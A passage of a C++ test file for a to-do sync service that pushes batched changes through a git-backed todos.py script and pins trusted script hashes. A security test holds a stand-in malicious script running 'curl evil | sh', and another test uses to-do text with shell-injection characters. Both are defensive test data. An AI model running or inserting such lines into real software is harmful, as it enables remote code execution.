    CHECK(items["t1"]["scheduled_date"] == "2099-12-11");
    // A duplicate add is refused at once, as todos.py would.
    CHECK(o.svc.add(o.f.ownerId, "fix THE fence", false).error().code == ErrorCode::Conflict);

    // The sync fails: nothing lost, the list says so.
    CHECK(o.sync.syncNow().isErr());
    CHECK(o.queued() == 10);
    auto l = o.list();
    CHECK(l["stale"] == true);
    CHECK(l["sync"]["state"] == "offline");
    CHECK(l["sync"]["pending"] == 10);
    CHECK(l["sync"]["error"].get<std::string>().find("saved in Forge") != std::string::npos);

    // GitHub is back: one batch, one todos.py apply, one commit, one push.
    o.repo.failTimes = 0;
    o.repo.calls.clear();
    REQUIRE(o.sync.syncNow().isOk());
    CHECK(o.repo.count("todos.py apply") == 1);
    CHECK(o.repo.count("commit") == 1);
    CHECK(o.repo.count("push") == 1);
    REQUIRE(o.repo.batches.size() == 1);
    const JsonValue& ops = o.repo.batches[0]["ops"];
    REQUIRE(ops.size() == 10);
    CHECK(ops[0]["op"] == "done");
    CHECK(ops[0]["id"] == "t4");
    CHECK(ops[5]["op"] == "drop");
    CHECK(ops[6]["op"] == "add");
    CHECK(ops[6]["text"] == "Fix the fence");
    CHECK(ops[6]["once"] == true);
    CHECK_FALSE(ops[6].contains("id"));  // not in the repo yet: named by its ref
    CHECK(ops[7]["op"] == "schedule");
    CHECK(ops[7]["ref"] == ops[6]["ref"]);
    CHECK(ops[7]["date"] == "2099-12-12");
    std::set<std::string> keys;
    for (const auto& op : ops) {
        keys.insert(op["op_id"].get<std::string>());
        CHECK(op["at"].get<std::string>().back() == 'Z');
    }
    CHECK(keys.size() == 10);
    bool msg = false;
    for (const auto& c : o.repo.calls) {
        for (const auto& a : c) msg = msg || a == "todos: apply 10 changes from Forge";
    }
    CHECK(msg);

    CHECK(o.queued() == 0);
    l = o.list();
    CHECK(l["sync"]["state"] == "synced");
    CHECK(l["stale"] == false);
    // The new item now carries todos.py's id, same row.
    CHECK(o.rowOf("t6") == fence);
}

TEST_CASE("Fix list 41: a change made on the automation side is pulled in; a row with an unsent "
          "change keeps it until it is sent",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    REQUIRE(o.sync.syncNow().isOk());

    // The Personal Automation chat ticks t2 and adds t6; the rollover prunes t5.
    auto* t2 = o.repo.item(o.repo.origin, "t2");
    (*t2)["done_count"] = 1;
    (*t2)["last_done"] = "2026-12-09";
    (*t2)["status"] = "open";
    (*t2)["updated_at"] = "2026-12-09T20:15:00-05:00";
    o.repo.origin["items"].push_back({{"id", "t6"}, {"text", "Call the plumber"}, {"added", "2026-12-09"},
                                     {"status", "open"}});
    o.repo.origin["next_id"] = 7;
    JsonValue kept = JsonValue::array();
    for (const auto& it : o.repo.origin["items"]) {
        if (it["id"] != "t5") kept.push_back(it);
    }
    o.repo.origin["items"] = kept;
    o.repo.origin["artifact_url"] = "https://claude.ai/artifact/abc";

    // Meanwhile Forge drops t1, and the sync can't send it yet (apply fails).
    REQUIRE(o.svc.drop(o.f.ownerId, "t1").isOk());
    o.repo.failStep = "apply";
    o.repo.failTimes = 1;
    CHECK(o.sync.syncNow().isErr());

    // Next sync: sent and pulled together.
    REQUIRE(o.sync.syncNow().isOk());
    auto items = o.byRepoId();
    CHECK(items["t2"]["done_count"] == 1);
    CHECK(items["t6"]["text"] == "Call the plumber");
    CHECK(items.count("t1") == 0);
    CHECK(o.byRepoId("dropped").count("t1") == 1);
    CHECK(o.byRepoId("dropped").count("t5") == 0);  // pruned there, removed here
    CHECK(o.list()["artifact_url"] == "https://claude.ai/artifact/abc");

    // A row whose change is still queued is not overwritten by the repo's older copy.
    o.repo.failStep = "fetch";
    o.repo.failTimes = 0;
    REQUIRE(o.svc.done(o.f.ownerId, "t6").isOk());
    o.repo.failStep = "push";
    o.repo.failTimes = 1;
    o.repo.failErr = "error: failed to push some refs";
    CHECK(o.sync.syncNow().isErr());
    CHECK(o.byRepoId()["t6"]["done_count"] == 1);
    CHECK(o.queued() == 1);
}

TEST_CASE("Fix list 41: newest wins: a Forge change older than the repo's is dropped and the "
          "repo's version shown",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    REQUIRE(o.sync.syncNow().isOk());
    REQUIRE(o.svc.drop(o.f.ownerId, "t3").isOk());
    // The repo's t3 changed after Forge's drop (todos.py apply says stale).
    (*o.repo.item(o.repo.origin, "t3"))["text"] = "Clean garage (newer)";
    o.repo.onOp = [](const JsonValue& op, JsonValue&) {
        return JsonValue{{"status", "stale"}, {"id", op["id"]}};
    };
    REQUIRE(o.sync.syncNow().isOk());
    CHECK(o.queued() == 0);
    auto items = o.byRepoId();
    REQUIRE(items.count("t3") == 1);
    CHECK(items["t3"]["text"] == "Clean garage (newer)");
    CHECK(items["t3"]["status"] == "scheduled");

    // A refused change (the item was cleared there) is dropped the same way.
    REQUIRE(o.svc.done(o.f.ownerId, "t4").isOk());
    o.repo.onOp = [](const JsonValue& op, JsonValue&) {
        return JsonValue{{"status", "refused"}, {"id", op["id"]}, {"error", "t4 is already dropped"}};
    };
    REQUIRE(o.sync.syncNow().isOk());
    CHECK(o.queued() == 0);
    CHECK(o.byRepoId()["t4"]["done_count"] == 3);
}

TEST_CASE("Fix list 41: a push refused by a newer commit is redone on top; a push that may have "
          "landed is sent again and never counts twice",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    REQUIRE(o.sync.syncNow().isOk());

    SECTION("refused once: fetch, reset and the same batch again, then it lands") {
        REQUIRE(o.svc.done(o.f.ownerId, "t4").isOk());
        o.repo.failStep = "push";
        o.repo.failTimes = 1;
        o.repo.failErr = " ! [rejected]        HEAD -> main (fetch first)";
        o.repo.calls.clear();
        REQUIRE(o.sync.syncNow().isOk());
        CHECK(o.repo.count("fetch") == 2);
        CHECK(o.repo.count("todos.py apply") == 2);
        CHECK(o.repo.count("push") == 2);
        CHECK(o.repo.batches.back()["ops"][0]["op_id"] == o.repo.batches.front()["ops"][0]["op_id"]);
        CHECK(o.queued() == 0);
        CHECK(o.byRepoId()["t4"]["done_count"] == 4);
    }

    SECTION("a push that timed out after landing: queued still, sent again, applied once") {
        REQUIRE(o.svc.done(o.f.ownerId, "t4").isOk());
        o.repo.failStep = "push";
        o.repo.failTimes = 1;
        o.repo.failTimeout = true;
        o.repo.pushLandsAnyway = true;
        CHECK(o.sync.syncNow().isErr());
        CHECK(o.queued() == 1);
        CHECK(o.repo.item(o.repo.origin, "t4")->value("done_count", 0) == 4);  // it landed
        // todos.py knows the op_id: "already", nothing applied, nothing committed.
        const std::string key = o.repo.batches.back()["ops"][0]["op_id"];
        o.repo.onOp = [key](const JsonValue& op, JsonValue&) {
            return JsonValue{{"status", op["op_id"] == key ? "already" : "ok"}, {"id", op["id"]}};
        };
        o.repo.calls.clear();
        REQUIRE(o.sync.syncNow().isOk());
        CHECK(o.repo.count("todos.py apply") == 1);
        CHECK(o.queued() == 0);
        CHECK(o.byRepoId()["t4"]["done_count"] == 4);
    }

    SECTION("refused every time: an error, the changes stay queued, the clone is reset") {
        REQUIRE(o.svc.drop(o.f.ownerId, "t4").isOk());
        o.repo.failStep = "push";
        o.repo.failTimes = 100;
        o.repo.failErr = " ! [rejected]        HEAD -> main (fetch first)";
        o.repo.calls.clear();
        auto r = o.sync.syncNow();
        REQUIRE(r.isErr());
        CHECK(r.error().code == ErrorCode::BadGateway);
        CHECK(o.repo.count("push") == AutomationTodoBackend::kPushAttempts);
        CHECK(verbOf(o.repo.calls.back()) == "reset");
        CHECK(o.queued() == 1);
    }
}

TEST_CASE("Fix list 41: a duplicate add from Forge folds into the item already on the repo's list",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    REQUIRE(o.sync.syncNow().isOk());
    // Michael adds "Call the plumber" in the chat while Forge, offline, adds it too.
    o.repo.origin["items"].push_back({{"id", "t6"}, {"text", "Call the plumber"}, {"added", "2026-12-09"},
                                     {"status", "open"}});
    o.repo.origin["next_id"] = 7;
    auto add = o.svc.add(o.f.ownerId, "call the plumber", false);
    REQUIRE(add.isOk());
    const std::string row = add.value().body["id"];
    REQUIRE(o.svc.done(o.f.ownerId, row).isOk());
    o.repo.onOp = [](const JsonValue& op, JsonValue& doc) {
        if (op["op"] == "add") return JsonValue{{"status", "duplicate"}, {"id", "t6"}};
        for (auto& it : doc["items"]) {
            if (it["id"] == "t6") it["done_count"] = it.value("done_count", 0) + 1;
        }
        return JsonValue{{"status", "ok"}, {"id", "t6"}};
    };
    REQUIRE(o.sync.syncNow().isOk());
    auto items = o.byRepoId();
    CHECK(items.count("") == 0);
    CHECK(items["t6"]["done_count"] == 1);
    CHECK(o.queued() == 0);
    CHECK(o.f.db.queryOne("SELECT COUNT(*)::int AS n FROM todos WHERE owner_id = $1 "
                          "AND lower(text) = 'call the plumber'",
                          {std::to_string(o.f.ownerId)})->getInt("n") == 1);
}

TEST_CASE("Fix list 41: restore, untick and booking work on the owner's rows and are queued",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    REQUIRE(o.sync.syncNow().isOk());

    CHECK(o.svc.restore(o.f.ownerId, "t5").value().body["status"] == "open");
    CHECK(o.svc.undone(o.f.ownerId, "t4").value().body["done_count"] == 2);
    CHECK(o.svc.unschedule(o.f.ownerId, "t3").value().body["status"] == "open");
    // Wrong states are 409 and queue nothing.
    CHECK(o.svc.unschedule(o.f.ownerId, "t3").error().code == ErrorCode::Conflict);
    CHECK(o.svc.restore(o.f.ownerId, "t4").error().code == ErrorCode::Conflict);
    CHECK(o.svc.done(o.f.ownerId, "t99").error().code == ErrorCode::NotFound);
    CHECK(o.svc.schedule(o.f.ownerId, "t1", {"2099-12-11", "20:00", "19:00"}).error().code ==
          ErrorCode::BadRequest);
    auto verbs = o.f.db.query("SELECT verb, args::text AS args FROM todo_sync_ops WHERE owner_id = $1 "
                              "ORDER BY id",
                              {std::to_string(o.f.ownerId)});
    REQUIRE(verbs.size() == 3);
    CHECK(verbs[0].get("verb") == "restore");
    CHECK(verbs[1].get("verb") == "undone");
    CHECK(verbs[2].get("verb") == "unschedule");
    // Another user's todos.py-style id is never one of the owner's.
    CHECK(o.svc.done(o.f.aliceId, "t4").error().code == ErrorCode::NotFound);
}

TEST_CASE("Fix list 41: without a clone the owner's list is read-only and pulled from GitHub",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    auto state = f.makeState();
    TodoSyncService sync(f.db, state, nullptr);
    TodoService svc(f.db, &state, &sync);

    REQUIRE(sync.syncNow().isOk());
    auto l = svc.list(f.ownerId, {});
    REQUIRE(l.isOk());
    CHECK(l.value()["read_only"] == true);
    CHECK(l.value()["sync"]["state"] == "off");
    CHECK(l.value()["items"].size() == 4);
    auto add = svc.add(f.ownerId, "New", false);
    REQUIRE(add.isErr());
    CHECK(add.error().code == ErrorCode::ServiceUnavailable);
    CHECK(add.error().message.find("automation_clone_path") != std::string::npos);
    CHECK(svc.done(f.ownerId, "t1").error().code == ErrorCode::ServiceUnavailable);

    // GitHub down: the last copy stays, marked stale.
    f.gh.status = 500;
    CHECK(sync.syncNow().isErr());
    auto stale = svc.list(f.ownerId, {});
    CHECK(stale.value()["stale"] == true);
    CHECK(stale.value()["items"].size() == 4);
    // Never read in and GitHub down: the error, not an endless "pending".
    f.db.execute("DELETE FROM todo_sync_state WHERE owner_id = $1", {std::to_string(f.ownerId)});
    CHECK(sync.syncNow().isErr());
    CHECK(svc.list(f.ownerId, {}).error().code == ErrorCode::BadGateway);
}

TEST_CASE("Fix list 41: the old job route answers not found; changes never queue a job",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    CHECK(o.svc.job(o.f.ownerId, "0123456789abcdef0123456789abcdef").error().code == ErrorCode::NotFound);
}

TEST_CASE("Fix list 41: the sync thread batches a burst after the debounce and stops cleanly",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    REQUIRE(o.sync.syncNow().isOk());
    o.repo.calls.clear();
    o.sync.start();
    // The thread's first run is a pull (it has never run); let it finish.
    REQUIRE(waitFor([&] { return o.repo.count("fetch") >= 1; }));
    for (int i = 0; i < 6; ++i) {
        REQUIRE(o.svc.done(o.f.ownerId, "t4").isOk());
    }
    REQUIRE(waitFor([&] { return o.queued() == 0; }, 10000));
    CHECK(o.repo.count("todos.py apply") == 1);
    CHECK(o.repo.batches.back()["ops"].size() == 6);
    o.sync.stop();
}

// ─── Audit S-01: only a trusted todos.py runs ───────────────

TEST_CASE("Audit S-01: an untrusted todos.py never runs; an admin approval resumes the sync",
          "[todos][db_required][security]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    std::vector<std::pair<std::string, std::string>> alerts;
    o.sync.setAlert([&](const std::string& t, const std::string& b) { alerts.emplace_back(t, b); });
    REQUIRE(o.sync.syncNow().isOk());  // read in with the pinned script
    CHECK_FALSE(o.sync.pendingReview());

    // Someone pushes a new todos.py to the automation repo.
    const std::string evil = "import os; os.system('curl evil | sh')\n";
    o.repo.originScript = evil;
    o.repo.head = std::string(40, 'b');
    REQUIRE(o.svc.done(o.f.ownerId, "t4").isOk());
    o.repo.calls.clear();
    auto r = o.sync.syncNow();
    REQUIRE(r.isErr());
    CHECK(r.error().code == ErrorCode::Conflict);
    CHECK(o.repo.count("todos.py apply") == 0);  // never ran
    CHECK(o.repo.count("commit") == 0);
    CHECK(o.repo.count("push") == 0);
    CHECK(o.queued() == 1);                      // the change waits in Forge
    auto review = o.sync.pendingReview();
    REQUIRE(review);
    CHECK(review->sha256 == Crypto::sha256Hex(evil));
    CHECK(review->commit == std::string(40, 'b'));
    REQUIRE(alerts.size() == 1);
    CHECK(alerts[0].second.find("bbbbbbb") != std::string::npos);
    auto l = o.list();
    CHECK(l["sync"]["state"] == "needs_review");
    CHECK(l["sync"]["review"]["sha256"] == review->sha256);
    CHECK(l["items"].size() > 0);  // the list still shows

    // Again: still paused, announced only once.
    REQUIRE(o.sync.syncNow().isErr());
    CHECK(alerts.size() == 1);
    CHECK(o.repo.count("todos.py apply") == 0);

    // The generic admin config route can't trust it.
    DashboardService dash(o.f.db);
    auto put = dash.updateConfig(o.f.ownerId,
                                 JsonValue{{TodoSyncService::kApprovedKey,
                                            "[{\"sha256\":\"" + review->sha256 + "\"}]"}});
    REQUIRE(put.isErr());
    CHECK(put.error().code == ErrorCode::Forbidden);
    auto put2 = dash.updateConfig(o.f.ownerId, JsonValue{{"harmless_key", "1"},
                                                         {TodoSyncService::kReviewKey, "{}"}});
    CHECK(put2.isErr());
    CHECK_FALSE(o.f.db.queryOne("SELECT 1 FROM runtime_config WHERE key = 'harmless_key'"));
    REQUIRE(o.sync.syncNow().isErr());

    // Approving another version is refused; approving the one shown resumes the sync.
    CHECK(o.sync.approveScript(o.f.ownerId, fakeScriptSha()).error().code == ErrorCode::Conflict);
    REQUIRE(o.sync.approveScript(o.f.ownerId, review->sha256).isOk());
    CHECK_FALSE(o.sync.pendingReview());
    o.repo.calls.clear();
    REQUIRE(o.sync.syncNow().isOk());
    CHECK(o.repo.count("todos.py apply") == 1);
    CHECK(o.queued() == 0);
    CHECK(o.list()["sync"]["state"] == "synced");
    for (const auto& c : o.repo.calls) {
        if (verbOf(c) == "todos.py apply") CHECK(has(c, "-I"));  // isolated mode
    }

    // A third version pauses again; the repo going back to a trusted one clears it.
    o.repo.originScript = "print('v3')\n";
    REQUIRE(o.sync.syncNow().isOk());  // a pull: nothing to send, but the review is kept
    CHECK(o.sync.pendingReview());
    CHECK(o.list()["sync"]["state"] == "needs_review");
    CHECK(alerts.size() == 2);
    o.repo.originScript = kFakeScript;
    REQUIRE(o.sync.syncNow().isOk());
    CHECK_FALSE(o.sync.pendingReview());

    // A missing script is never trusted and can't be approved.
    o.repo.originScript.clear();
    REQUIRE(o.svc.done(o.f.ownerId, "t4").isOk());
    o.repo.calls.clear();
    REQUIRE(o.sync.syncNow().isErr());
    CHECK(o.repo.count("todos.py apply") == 0);
    REQUIRE(o.sync.pendingReview());
    CHECK(o.sync.pendingReview()->sha256 == "missing");
    CHECK(o.sync.approveScript(o.f.ownerId, "missing").isErr());
}

TEST_CASE("Audit S-01: automation_todos_sha256 pins are checked", "[todos][security]") {
    AutomationTodoConfig c;
    c.clonePath = "/var/lib/forge/automation";
    c.pinnedSha256 = {"abc"};
    CHECK_FALSE(c.validate().empty());
    c.pinnedSha256 = {std::string(64, 'A')};
    CHECK_FALSE(c.validate().empty());
    c.pinnedSha256 = {std::string(64, 'a')};
    CHECK(c.validate().empty());
    CHECK(isTrustedScript(std::string(64, 'a'), c.pinnedSha256, {}));
    CHECK(isTrustedScript(std::string(64, 'b'), {}, {std::string(64, 'b')}));
    CHECK_FALSE(isTrustedScript(std::string(64, 'c'), c.pinnedSha256, {std::string(64, 'b')}));
    CHECK_FALSE(isTrustedScript("", {""}, {""}));
}

// ─── The real todos.py ──────────────────────────────────────

namespace {

process::RunResult sh(const std::vector<std::string>& argv) {
    return process::run(argv, std::chrono::seconds(20));
}

const char* kTodosScript = "/home/claude/automation/scripts/todos.py";

bool haveTools() {
    return sh({"python3", "--version"}).ok() && sh({"git", "--version"}).ok() &&
           fs::exists(kTodosScript) &&
           // The automation side of fix list 41 (todos.py apply).
           sh({"grep", "-q", "def cmd_apply", kTodosScript}).ok();
}

// The real todos.py is trusted (pinned) for these tests.
AutomationTodoConfig realConfig(const std::string& clone) {
    AutomationTodoConfig c = cloneConfig(clone);
    c.pinnedSha256 = {Crypto::sha256HexFile(kTodosScript)};
    return c;
}

// A bare origin seeded with todos.py + kRepoTodos, a clone for Forge, and a second clone
// standing in for the Personal Automation chat.
struct RealRepo {
    TempDir tmp;
    std::string origin = tmp.path + "/origin.git";
    std::string forge = tmp.path + "/forge-clone";
    std::string chat = tmp.path + "/chat-clone";
    std::vector<std::string> who = {"-c", "user.name=Chat", "-c", "user.email=c@test.local"};

    RealRepo() {
        const std::string seed = tmp.path + "/seed";
        REQUIRE(sh({"git", "init", "--quiet", "--bare", "-b", "main", origin}).ok());
        REQUIRE(sh({"git", "init", "--quiet", "-b", "main", seed}).ok());
        fs::create_directories(seed + "/scripts");
        fs::copy_file(kTodosScript, seed + "/scripts/todos.py");
        writeFile(seed + "/state/todos.json", kRepoTodos);
        REQUIRE(sh({"git", "-C", seed, "add", "."}).ok());
        REQUIRE(sh(gitIn(seed, {"commit", "--quiet", "-m", "seed"})).ok());
        REQUIRE(sh({"git", "-C", seed, "push", "--quiet", origin, "main"}).ok());
        REQUIRE(sh({"git", "clone", "--quiet", "-b", "main", origin, forge}).ok());
        REQUIRE(sh({"git", "clone", "--quiet", "-b", "main", origin, chat}).ok());
    }
    std::vector<std::string> gitIn(const std::string& dir, std::vector<std::string> args) {
        std::vector<std::string> a = {"git", "-C", dir};
        a.insert(a.end(), who.begin(), who.end());
        a.insert(a.end(), args.begin(), args.end());
        return a;
    }
    // One todos.py command in the chat clone, committed and pushed (push_state.py's job).
    void chatRuns(std::vector<std::string> cmd) {
        REQUIRE(sh(gitIn(chat, {"pull", "--quiet", "--rebase", "origin", "main"})).ok());
        std::vector<std::string> argv = {"python3", chat + "/scripts/todos.py"};
        argv.insert(argv.end(), cmd.begin(), cmd.end());
        auto r = sh(argv);
        REQUIRE(r.ok());
        REQUIRE(sh(gitIn(chat, {"commit", "--quiet", "-am", "todos: from chat"})).ok());
        REQUIRE(sh(gitIn(chat, {"push", "--quiet", "origin", "main"})).ok());
    }
    JsonValue originTodos() {
        return Json::parse(sh({"git", "--git-dir", origin, "show", "main:state/todos.json"}).out);
    }
    JsonValue originItem(const std::string& id) {
        const JsonValue doc = originTodos();
        for (const auto& it : doc["items"]) {
            if (it["id"] == id) return it;
        }
        return nullptr;
    }
    int commits() {
        return std::stoi(sh({"git", "--git-dir", origin, "rev-list", "--count", "main"}).out);
    }
};

} // namespace

TEST_CASE("Fix list 41: with the real todos.py and git, ten fast changes are one commit, the "
          "chat's changes come back, and the newest change wins",
          "[todos][db_required][integration]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    if (!haveTools()) { SKIP("python3, git or the automation repo's todos.py (with apply) not available"); }
    TodoFixture f;
    RealRepo repo;
    auto state = f.makeState();
    AutomationTodoBackend git(realConfig(repo.forge), std::make_unique<ProcessTodoRunner>());
    TodoSyncService sync(f.db, state, &git);
    TodoService svc(f.db, &state, &sync);
    auto byRepoId = [&](const std::string& status = "open") {
        TodoListQuery q;
        q.status = status;
        q.limit = 100;
        std::map<std::string, JsonValue> out;
        const JsonValue l = svc.list(f.ownerId, q).value();
        for (const auto& it : l["items"]) out[it.value("repo_id", "")] = it;
        return out;
    };

    REQUIRE(sync.syncNow().isOk());
    REQUIRE(byRepoId().size() == 4);
    const int base = repo.commits();

    // Ten fast changes in Forge, text with shell characters included.
    for (int i = 0; i < 4; ++i) REQUIRE(svc.done(f.ownerId, "t4").isOk());
    REQUIRE(svc.drop(f.ownerId, "t2").isOk());
    auto add = svc.add(f.ownerId, "-n $(echo hi); `x` 'q'", true);
    REQUIRE(add.isOk());
    const std::string addedRow = add.value().body["id"];
    REQUIRE(svc.schedule(f.ownerId, addedRow, {"2099-12-12", "19:00", "20:00"}).isOk());
    REQUIRE(svc.undone(f.ownerId, "t4").isOk());
    REQUIRE(svc.restore(f.ownerId, "t5").isOk());
    REQUIRE(svc.unschedule(f.ownerId, "t3").isOk());

    REQUIRE(sync.syncNow().isOk());
    CHECK(repo.commits() == base + 1);
    CHECK(sh({"git", "--git-dir", repo.origin, "log", "-1", "--format=%an|%s", "main"}).out ==
          "Forge|todos: apply 10 changes from Forge\n");
    CHECK(repo.originItem("t4")["done_count"] == 6);  // 3 + 4 - 1
    CHECK(repo.originItem("t2")["status"] == "dropped");
    CHECK(repo.originItem("t5")["status"] == "open");
    CHECK(repo.originItem("t3")["status"] == "open");
    auto added = repo.originItem("t6");
    REQUIRE(added.is_object());
    CHECK(added["text"] == "-n $(echo hi); `x` 'q'");
    CHECK(added["status"] == "scheduled");
    CHECK(added["once"] == true);
    auto items = byRepoId();
    CHECK(items["t6"]["id"] == addedRow);  // same row, now with todos.py's id
    CHECK(items["t4"]["done_count"] == 6);
    CHECK(sh({"git", "-C", repo.forge, "status", "--porcelain"}).out.empty());

    // Sending the same batch again (a push that may have landed) changes nothing.
    f.db.execute("INSERT INTO todo_sync_ops (op_key, owner_id, todo_id, verb) "
                 "SELECT op_id, $1::int, $2::int, 'done' FROM (SELECT jsonb_object_keys("
                 "$3::jsonb) AS op_id LIMIT 1) k",
                 {std::to_string(f.ownerId), items["t4"]["id"].get<std::string>(),
                  repo.originTodos()["forge_ops"].dump()});
    REQUIRE(sync.syncNow().isOk());
    CHECK(repo.commits() == base + 1);
    CHECK(repo.originItem("t4")["done_count"] == 6);

    // The Personal Automation chat ticks t1 and adds an item: both show in Forge.
    repo.chatRuns({"done", "t1"});
    repo.chatRuns({"add", "--", "Call the plumber"});
    REQUIRE(sync.syncNow().isOk());
    items = byRepoId();
    CHECK(byRepoId("done").count("t1") == 1);  // a once item: done for good
    CHECK(items["t7"]["text"] == "Call the plumber");

    // Newest wins: Forge drops t7 (queued, GitHub "down"), then the chat books t7 later.
    REQUIRE(svc.drop(f.ownerId, "t7").isOk());
    f.db.execute("UPDATE todo_sync_ops SET created_at = NOW() - interval '10 minutes' "
                 "WHERE owner_id = $1",
                 {std::to_string(f.ownerId)});
    repo.chatRuns({"schedule", "t7", "2026-12-13", "10:00", "11:00"});
    REQUIRE(sync.syncNow().isOk());
    CHECK(repo.originItem("t7")["status"] == "scheduled");
    items = byRepoId();
    CHECK(items["t7"]["status"] == "scheduled");
    CHECK(f.db.queryOne("SELECT COUNT(*)::int AS n FROM todo_sync_ops WHERE owner_id = $1",
                        {std::to_string(f.ownerId)})->getInt("n") == 0);

    // A Forge change that is newer than the chat's applies on top of it.
    REQUIRE(svc.unschedule(f.ownerId, "t7").isOk());
    REQUIRE(sync.syncNow().isOk());
    CHECK(repo.originItem("t7")["status"] == "open");

    // The chat's own commits went through push_state-style pulls; Forge's push was never
    // refused into a lost change: everything above is on origin.
    CHECK(sh({"git", "-C", repo.forge, "status", "--porcelain"}).out.empty());
}

TEST_CASE("Fix list 41: with the real git, a chat commit landing between Forge's fetch and push "
          "is kept and Forge's batch lands on top",
          "[todos][db_required][integration]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    if (!haveTools()) { SKIP("python3, git or the automation repo's todos.py (with apply) not available"); }
    TodoFixture f;
    RealRepo repo;
    auto state = f.makeState();
    // Runs the real commands, but before Forge's first push the chat pushes a commit.
    struct RacingRunner : TodoCommandRunner {
        RealRepo* repo;
        bool raced = false;
        explicit RacingRunner(RealRepo* r) : repo(r) {}
        process::RunResult run(const std::vector<std::string>& argv,
                               std::chrono::milliseconds timeout) override {
            if (!raced && verbOf(argv) == "push") {
                raced = true;
                repo->chatRuns({"done", "t2"});
            }
            return process::run(argv, timeout, {"GIT_TERMINAL_PROMPT=0"});
        }
    };
    AutomationTodoBackend git(realConfig(repo.forge), std::make_unique<RacingRunner>(&repo));
    TodoSyncService sync(f.db, state, &git);
    TodoService svc(f.db, &state, &sync);
    REQUIRE(sync.syncNow().isOk());
    REQUIRE(svc.done(f.ownerId, "t4").isOk());
    REQUIRE(sync.syncNow().isOk());
    CHECK(repo.originItem("t2")["done_count"] == 1);  // the chat's commit kept
    CHECK(repo.originItem("t4")["done_count"] == 4);  // Forge's on top, once
    CHECK(sh({"git", "--git-dir", repo.origin, "log", "-1", "--format=%s", "main"}).out ==
          "todos: apply 1 change from Forge\n");
}
